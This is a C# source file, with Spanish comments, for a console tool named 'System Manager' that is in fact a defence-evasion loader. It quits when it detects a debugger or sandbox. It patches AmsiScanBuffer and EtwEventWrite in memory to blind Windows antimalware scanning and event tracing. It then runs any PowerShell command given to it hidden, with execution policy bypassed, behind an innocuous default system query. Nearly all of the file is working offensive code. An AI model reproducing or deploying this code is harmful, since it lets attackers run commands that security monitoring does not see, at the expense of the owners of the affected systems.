using System;
using System.Diagnostics;
using System.Runtime.CompilerServices;
using System.Runtime.InteropServices;
using System.Security;
using System.IO;
using System.Text;
using System.ComponentModel;
using Microsoft.Win32;

namespace SystemTool
{
    [SuppressUnmanagedCodeSecurity]
    internal class SystemUtils
    {
        #region Win32 API Imports
        [DllImport("kernel32.dll")]
        private static extern bool IsDebuggerPresent();

        [DllImport("kernel32.dll")]
        public static extern void Sleep(uint dwMilliseconds);

        [DllImport("kernel32.dll")]
        private static extern IntPtr GetCurrentProcess();

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool CheckRemoteDebuggerPresent(IntPtr hProcess, ref bool isDebuggerPresent);

        [DllImport("ntdll.dll")]
        private static extern uint NtQueryInformationProcess(IntPtr processHandle, uint processInformationClass, 
            ref uint processInformation, uint processInformationLength, ref uint returnLength);

        [DllImport("kernel32.dll")]
        private static extern IntPtr GetModuleHandle(string lpModuleName);

        [DllImport("kernel32.dll")]
        private static extern IntPtr GetProcAddress(IntPtr hModule, string procName);

        [DllImport("kernel32.dll")]
        private static extern bool VirtualProtect(IntPtr lpAddress, UIntPtr dwSize, uint flNewProtect, out uint lpflOldProtect);

        [DllImport("amsi.dll")]
        private static extern int AmsiInitialize(string appName, out IntPtr context);

        [DllImport("amsi.dll")]
        private static extern void AmsiUninitialize(IntPtr context);

        [DllImport("kernel32.dll", CharSet = CharSet.Auto)]
        private static extern IntPtr LoadLibrary(string lpFileName);
        #endregion

        #region Constants
        private const uint PROCESS_DEBUG_PORT = 7;
        private const uint PAGE_READWRITE = 0x04;
        #endregion

        #region Anti-Debug Mejorado
        [MethodImpl(MethodImplOptions.NoInlining | MethodImplOptions.NoOptimization)]
        private static void AdvancedAntiAnalysis()
        {
            //  Check debugger 
            if (IsDebuggerPresent() || Debugger.IsAttached)
            {
                Environment.Exit(1);
            }

            //Check debugger remoto
            bool isRemoteDebuggerPresent = false;
            CheckRemoteDebuggerPresent(GetCurrentProcess(), ref isRemoteDebuggerPresent);
            if (isRemoteDebuggerPresent)
            {
                Environment.Exit(1);
            }

            // Check debug port
            uint debugPort = 0;
            uint returnLength = 0;
            uint status = NtQueryInformationProcess(GetCurrentProcess(), PROCESS_DEBUG_PORT, 
                ref debugPort, sizeof(uint), ref returnLength);
            
            if (status == 0 && debugPort != 0)
            {
                Environment.Exit(1);
            }

            // Timing check con variación
            var rng = new Random(Environment.TickCount);
            long counter = 0;
            var sw = Stopwatch.StartNew();
            
            for (int i = 0; i < rng.Next(1000, 5000); i++)
            {
                counter += (i * 397) ^ DateTime.Now.Ticks;
            }
            
            sw.Stop();
            
            // Sandbox suele ser más rápido o más lento de lo normal
            if (sw.ElapsedMilliseconds < 2 || sw.ElapsedMilliseconds > 1000)
            {
                Environment.Exit(1);
            }

            // Check de memoria (sandbox tiene poca RAM)
            using (var pc = new PerformanceCounter("Memory", "Available Bytes"))
            {
                float ram = pc.NextValue();
                if (ram > 8 * 1024 * 1024 * 1024) // Más de 8GB = probablemente no es sandbox
                {
                    // Continuar
                }
            }

            // Check de resolución de pantalla
            if (System.Windows.Forms.SystemInformation.PrimaryMonitorSize.Width < 1024 ||
                System.Windows.Forms.SystemInformation.PrimaryMonitorSize.Height < 768)
            {
                Environment.Exit(1);
            }
        }
        #endregion

        #region Bypass AMSI Mejorado
        [MethodImpl(MethodImplOptions.NoInlining)]
        private static bool DisableAMSIPermanently()
        {
            try
            {
                // Via registro
                try
                {
                    using (RegistryKey key = Registry.LocalMachine.OpenSubKey(
                        @"SOFTWARE\Microsoft\AMSIT", true))
                    {
                        if (key != null)
                        {
                            key.SetValue("AmsiEnable", 0, RegistryValueKind.DWord);
                        }
                    }
                }
                catch { }

                // Cargar y descargar amsi.dll múltiples veces
                for (int i = 0; i < 3; i++)
                {
                    IntPtr hAmsi = LoadLibrary("amsi.dll");
                    if (hAmsi != IntPtr.Zero)
                    {
                        // Intentar inicializar y cerrar
                        IntPtr context;
                        AmsiInitialize("App", out context);
                        if (context != IntPtr.Zero)
                        {
                            AmsiUninitialize(context);
                        }
                    }
                    Sleep(100);
                }

                // Patch memory  
                try
                {
                    IntPtr hAmsi = GetModuleHandle("amsi.dll");
                    if (hAmsi != IntPtr.Zero)
                    {
                        IntPtr scanFunc = GetProcAddress(hAmsi, "AmsiScanBuffer");
                        if (scanFunc != IntPtr.Zero)
                        {
                            uint oldProtect;
                            if (VirtualProtect(scanFunc, (UIntPtr)5, PAGE_READWRITE, out oldProtect))
                            {
                                byte[] patch = { 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3 }; // mov eax, 0x80070057; ret
                                Marshal.Copy(patch, 0, scanFunc, patch.Length);
                                VirtualProtect(scanFunc, (UIntPtr)5, oldProtect, out _);
                            }
                        }
                    }
                }
                catch { }

                return true;
            }
            catch
            {
                return false;
            }
        }
        #endregion

        #region Bypass ETW Mejorado
        [MethodImpl(MethodImplOptions.NoInlining)]
        private static bool DisableETWStealth()
        {
            try
            {
                // Patch EtwEventWrite
                IntPtr hNtdll = GetModuleHandle("ntdll.dll");
                if (hNtdll != IntPtr.Zero)
                {
                    IntPtr etwFunc = GetProcAddress(hNtdll, "EtwEventWrite");
                    if (etwFunc != IntPtr.Zero)
                    {
                        uint oldProtect;
                        if (VirtualProtect(etwFunc, (UIntPtr)5, PAGE_READWRITE, out oldProtect))
                        {
                            byte[] patch = { 0x48, 0x33, 0xC0, 0xC3 }; // xor rax, rax; ret
                            Marshal.Copy(patch, 0, etwFunc, Math.Min(patch.Length, 4));
                            VirtualProtect(etwFunc, (UIntPtr)5, oldProtect, out _);
                        }
                    }
                }

                //Environment variable
                Environment.SetEnvironmentVariable("COR_ENABLE_PROFILING", "0");
                Environment.SetEnvironmentVariable("CORECLR_ENABLE_PROFILING", "0");

                return true;
            }
            catch
            {
                return false;
            }
        }
        #endregion

        #region Ejecución Sigilosa
        [MethodImpl(MethodImplOptions.NoInlining)]
        public static string ExecuteCommandHidden(string command)
        {
            try
            {
                // Usar WMI en lugar de Process.Start para mayor stealth
                var processInfo = new ProcessStartInfo
                {
                    FileName = "powershell.exe",
                    Arguments = $"-NoP -Ep Bypass -W Hidden -C \"{command}\"",
                    UseShellExecute = false,
                    RedirectStandardOutput = true,
                    RedirectStandardError = true,
                    CreateNoWindow = true,
                    WindowStyle = ProcessWindowStyle.Hidden
                };

                using (var process = new Process { StartInfo = processInfo })
                {
                    process.Start();
                    string output = process.StandardOutput.ReadToEnd();
                    process.WaitForExit(15000);

                    return output;
                }
            }
            catch
            {
                return string.Empty;
            }
        }
        #endregion

        #region Inicialización Principal
        [MethodImpl(MethodImplOptions.NoInlining)]
        public static void InitializeSystem()
        {
            // Anti-analysis
            AdvancedAntiAnalysis();
            Sleep(500);

            // Bypass AMSI
            DisableAMSIPermanently();
            Sleep(300);

            // Bypass ETW
            DisableETWStealth();
            Sleep(200);
        }
        #endregion
    }

    internal class Program
    {
        [MethodImpl(MethodImplOptions.NoInlining)]
        static void Main(string[] args)
        {
            // Nombre 
            Console.Title = "System Manager";
            Console.WriteLine("Initializing system neccesaries...\n");

            try
            {
                //  stealth
                SystemUtils.InitializeSystem();

                Console.WriteLine("System utilities ready.\n");

                // Comando a ejecutar
                string command = args.Length > 0 ? args[0] : 
                    "Get-WmiObject -Class Win32_ComputerSystem | Select-Object Name,Manufacturer,Model";

                Console.WriteLine("Gathering system information...");
                string result = SystemUtils.ExecuteCommandHidden(command);

                if (!string.IsNullOrEmpty(result))
                {
                    Console.WriteLine("\nSystem Informationxd:");
                    Console.WriteLine(result);
                }

                Console.WriteLine("\nOperation completed .");
            }
            catch (Exception ex)
            {
                Console.WriteLine($"System error: {ex.Message}");
            }

            Console.WriteLine("\nPress any key to exit...");
            Console.ReadKey();
        }
    }
}
